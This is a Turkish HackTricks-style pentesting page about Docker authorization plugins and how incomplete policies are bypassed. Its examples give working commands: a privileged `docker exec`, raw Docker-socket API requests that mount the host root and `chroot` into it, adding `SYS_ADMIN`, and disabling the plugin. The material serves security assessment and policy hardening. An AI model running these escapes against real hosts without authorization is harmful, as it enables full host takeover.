# <span class="translation-source-anchor" id="runtime-authorization-plugins"></span>Çalışma Zamanı Yetkilendirme Eklentileri

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Çalışma zamanı yetkilendirme eklentileri, bir çağıranın belirli bir daemon eylemini gerçekleştirip gerçekleştiremeyeceğine karar veren ek bir politika katmanıdır. Docker bunun klasik örneğidir. Varsayılan olarak Docker daemon'uyla iletişim kurabilen herkes, daemon üzerinde fiilen geniş denetime sahiptir. Yetkilendirme eklentileri, kimliği doğrulanmış kullanıcıyı ve istenen API işlemini inceleyerek, ardından isteği politikaya göre kabul veya reddederek bu denetim alanını daraltmaya çalışır.

Bu konu ayrı bir sayfayı hak ediyor; çünkü saldırganın Docker API'sine veya `docker` grubundaki bir kullanıcıya zaten erişimi olduğunda istismar modelini değiştiriyor. Bu tür ortamlarda artık tek soru "daemon'a erişebilir miyim?" değil; aynı zamanda "daemon bir yetkilendirme katmanıyla korunuyor mu ve korunuyorsa bu katman ele alınmayan uç noktalar, zayıf JSON ayrıştırması veya eklenti yönetimi izinleri üzerinden aşılabilir mi?" sorusudur.

## <span class="translation-source-anchor" id="operation"></span>İşleyiş

Bir istek Docker daemon'una ulaştığında yetkilendirme alt sistemi, istek bağlamını kurulu bir veya daha fazla eklentiye iletebilir. Eklenti; kimliği doğrulanmış kullanıcının kimliğini, istek ayrıntılarını, seçili üstbilgileri ve içerik türünün uygun olduğu durumlarda istek veya yanıt gövdesinin bazı kısımlarını görür. Birden fazla eklenti zincirlenebilir ve erişim ancak tüm eklentiler isteğe izin verirse sağlanır.

Bu model kulağa güçlü geliyor, ancak güvenliği tamamen politika yazarının API'yi ne ölçüde anladığına bağlıdır. `docker run --privileged` komutunu engelleyen ancak `docker exec`'i göz ardı eden, üst düzey `Binds` gibi alternatif JSON anahtarlarını atlayan veya eklenti yönetimine izin veren bir eklenti, doğrudan ayrıcalık yükseltme yollarını açık bırakırken kısıtlama olduğu yönünde yanlış bir güven hissi yaratabilir.

## <span class="translation-source-anchor" id="common-plugin-targets"></span>Yaygın Eklenti Hedefleri

Politikanın gözden geçirilmesinde dikkat edilmesi gereken alanlar:

- konteyner oluşturma uç noktaları
- `HostConfig` alanları: `Binds`, `Mounts`, `Privileged`, `CapAdd`, `PidMode` ve ad alanı paylaşımı seçenekleri
- `docker exec` davranışı
- eklenti yönetimi uç noktaları
- amaçlanan politika modelinin dışında çalışma zamanı eylemlerini dolaylı olarak tetikleyebilen tüm uç noktalar

Geçmişte, Twistlock'un `authz` eklentisi ve `authobot` gibi basit eğitim amaçlı eklentiler, politika dosyaları ve kod yolları uç nokta-eylem eşlemesinin gerçekte nasıl uygulandığını gösterdiği için bu modeli incelemeyi kolaylaştırıyordu. Değerlendirme çalışmalarında çıkarılması gereken önemli ders, politika yazarının yalnızca en görünür CLI komutlarını değil, API'nin tüm yüzeyini anlaması gerektiğidir.

## <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

İlk amaç, gerçekte nelerin engellendiğini öğrenmektir. Daemon bir eylemi reddederse hata mesajı çoğu zaman eklentinin adını açığa çıkarır; bu da hangi denetimin kullanıldığını belirlemeye yardımcı olur:

```bash
docker ps
docker run --rm -it --privileged ubuntu:24.04 bash
docker plugin ls
```

Daha kapsamlı uç nokta profillemesine ihtiyacınız varsa `docker_auth_profiler` gibi araçlar yararlıdır; çünkü eklentinin gerçekte hangi API rotalarına ve JSON yapılarına izin verdiğini denetleme gibi aksi hâlde tekrarlayan bir işi otomatikleştirirler.

Ortam özel bir eklenti kullanıyorsa ve API ile etkileşim kurabiliyorsanız, hangi nesne alanlarının gerçekten filtrelendiğini belirleyin:

```bash
docker version
docker inspect <container> 2>/dev/null | head
curl --unix-socket /var/run/docker.sock http:/version
curl --unix-socket /var/run/docker.sock http:/v1.41/containers/json
```

Bu denetimler önemlidir; çünkü birçok yetkilendirme hatası kavramdan ziyade belirli alanlarla ilgilidir. Bir eklenti, eşdeğer API yapısını tamamen engellemeden bir CLI kalıbını reddedebilir.

### <span class="translation-source-anchor" id="full-example-docker-exec-adds-privilege-after-container-creation"></span>Tam Örnek: `docker exec` Kapsayıcı Oluşturulduktan Sonra Yetki Ekliyor

Ayrıcalıklı kapsayıcı oluşturmayı engelleyen, ancak kısıtlamasız kapsayıcı oluşturulmasına ve `docker exec` kullanımına izin veren bir politika yine de aşılabilir:

```bash
docker run -d --security-opt seccomp=unconfined --security-opt apparmor=unconfined ubuntu:24.04 sleep infinity
docker ps
docker exec -it --privileged <container_id> bash
```

Daemon ikinci adımı kabul ederse kullanıcı, politika yazarının kısıtlandığına inandığı bir kapsayıcının içinde ayrıcalıklı etkileşimli bir süreci yeniden elde etmiş olur.

Kısıtlı bir `sudo` kuralı, çağıran Docker soketine doğrudan erişemese bile aynı yolu açabilir. Örneğin, root yetkisiyle çalıştırılabilen bir `/usr/bin/docker exec *` izni, çağıranın Docker'ın `--privileged` ve `--user root` seçeneklerini sağlamasına olanak tanıyabilir. Çalışan bir kapsayıcı yine de gereklidir; bazı Linux ana makinelerinde `docker ps` komutu reddedildiğinde kapsayıcının kimliği, `containerd-shim` sürecinin komut satırında görülebilir. Kuralı, incelenmesi gereken bir ipucu olarak değerlendirin: etkin sudo politikasını, daemon'ın yetkilendirme denetimlerini, kullanıcı ad alanlarını ve ortaya çıkan sürecin bir ana makine aygıtına veya yazılabilir bir ana makine bağlamasına erişip erişemediğini doğrulayın. Docker, exec seçeneklerini [CLI başvuru belgesinde](https://docs.docker.com/reference/cli/docker/container/exec/) açıklar.

Çağıranın seçtiği Compose dosyasını kabul eden ve root olarak çalışan bir sarmalayıcı, yalnızca `privileged: true` değerini reddetmekle ve bağlama noktalarında `:ro` şartı koymakla kalmamalı, [Compose hizmet modelinin](https://docs.docker.com/reference/compose-file/services/) tamamını doğrulamalıdır. `cap_add`, `security_opt`, aygıtları, ad alanlarını, derleme girdilerini ve desteklenen her bir birim söz dizimini inceleyin. Daemon ve çekirdek politikasına bağlı olarak, uygun yeteneklere ve gevşetilmiş güvenlik kısıtlamalarına sahip bir kapsayıcının içinden salt okunur bir bağlama noktası yazılabilir hâle gelebilir. Yalnızca önek eşleşmesine dayanan ana makine yolu izin listelerinin ve son yol bileşenindeki sembolik bağ denetimlerinin de incelenmesi gerekir. Bir sudo kuralı ve sabit bir `docker-compose up` çağrısı, incelenmesi gereken bir adayı belirler; açıktan yararlanılıp yararlanılamayacağını sarmalayıcının etkin doğrulaması ve çalışma zamanı daemon kısıtlamaları belirler.

### <span class="translation-source-anchor" id="full-example-bind-mount-through-raw-api"></span>Tam Örnek: Ham API Üzerinden Bağlama Noktası

Bazı bozuk politikalar yalnızca tek bir JSON biçimini inceler. Kök dosya sistemi bağlama noktası tutarlı biçimde engellenmiyorsa ana makine yine de bağlanabilir:

```bash
docker version
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","Binds":["/:/host"]}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> chroot /host /bin/bash
```

Aynı fikir `HostConfig` altında da görülebilir:

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"Binds":["/:/host"]}}' \
  http:/v1.41/containers/create
```

Sonuç, ana makinenin tüm dosya sisteminden kaçıştır. Dikkat çekici nokta, aşmanın bir çekirdek hatasından değil, politikanın kapsamının eksik olmasından kaynaklanmasıdır.

### <span class="translation-source-anchor" id="full-example-unchecked-capability-attribute"></span>Tam Örnek: Denetlenmeyen Yetenek Özniteliği

Politika, yetenekle ilgili bir özniteliği filtrelemeyi unutursa saldırgan, tehlikeli bir yeteneği geri kazanan bir kapsayıcı oluşturabilir:

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"CapAdd":["SYS_ADMIN"]}}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> bash
capsh --print
```

`CAP_SYS_ADMIN` veya benzer ölçüde güçlü bir yetenek mevcut olduğunda, [capabilities.md](protections/capabilities.md) ve [privileged-containers.md](privileged-containers.md) dosyalarında açıklanan birçok kaçış tekniği kullanılabilir hâle gelir.

### <span class="translation-source-anchor" id="full-example-disabling-the-plugin"></span>Tam Örnek: Eklentiyi Devre Dışı Bırakma

Eklenti yönetimi işlemlerine izin veriliyorsa, en kolay atlatma yolu denetimi tamamen kapatmak olabilir:

```bash
docker plugin ls
docker plugin disable <plugin_name>
docker run --rm -it --privileged -v /:/host ubuntu:24.04 chroot /host /bin/bash
docker plugin enable <plugin_name>
```

Bu, kontrol düzlemi düzeyinde bir politika hatasıdır. Yetkilendirme katmanı mevcut olsa da kısıtlaması gereken kullanıcı, bu katmanı devre dışı bırakma iznini hâlâ elinde tutar.

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bu komutlar, bir politika katmanının mevcut olup olmadığını ve eksiksiz mi yoksa göstermelik mi olduğunu belirlemeyi amaçlar.

```bash
docker plugin ls
docker info 2>/dev/null | grep -i authorization
docker run --rm -it --privileged ubuntu:24.04 bash
curl --unix-socket /var/run/docker.sock http:/v1.41/plugins 2>/dev/null
```

Burada dikkat edilmesi gerekenler:

- Eklenti adı içeren ret mesajları, bir yetkilendirme katmanının varlığını doğrular ve çoğu zaman kullanılan uygulamayı tam olarak ortaya çıkarır.
- Saldırganın görebildiği bir eklenti listesi, devre dışı bırakma veya yeniden yapılandırma işlemlerinin mümkün olup olmadığını anlamaya yetebilir.
- Yalnızca belirgin CLI işlemlerini engelleyen, ancak ham API isteklerini engellemeyen bir politika, aksini kanıtlayana kadar atlatılabilir kabul edilmelidir.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Çalışma Zamanı Varsayılanları

| Çalışma zamanı / platform | Varsayılan durum | Varsayılan davranış | Yaygın manuel zayıflatma yöntemleri |
| --- | --- | --- | --- |
| Docker Engine | Varsayılan olarak etkin değildir | Bir yetkilendirme eklentisi yapılandırılmadıkça arka plan hizmetine erişim fiilen ya hep ya hiç şeklindedir | eksik eklenti politikası, izin listeleri yerine engelleme listeleri, eklenti yönetimine izin verilmesi, alan düzeyindeki kör noktalar |
| Podman | Yaygın, doğrudan bir karşılığı yoktur | Podman genellikle Docker tarzı yetkilendirme eklentilerinden ziyade Unix izinlerine, rootless çalıştırmaya ve API'yi kullanıma açma kararlarına dayanır | rootful Podman API'sini geniş çapta kullanıma açmak, soket izinlerinin zayıf olması |
| containerd / CRI-O | Farklı denetim modeli | Bu çalışma ortamları genellikle Docker yetkilendirme eklentileri yerine soket izinlerine, düğümler arasındaki güven sınırlarına ve daha üst katmanlardaki orkestratör denetimlerine dayanır | soketin iş yüklerine bağlanması, düğüm yerelinde zayıf güven varsayımları |
| Kubernetes | Docker authz eklentilerini değil, API sunucusu ve kubelet katmanlarındaki kimlik doğrulama ve yetkilendirmeyi kullanır | Küme RBAC'i ve kabul denetimleri başlıca politika katmanıdır | aşırı geniş RBAC, zayıf kabul politikası, kubelet veya çalışma zamanı API'lerinin doğrudan açığa çıkarılması |

{{#include ../../../banners/hacktricks-training.md}}
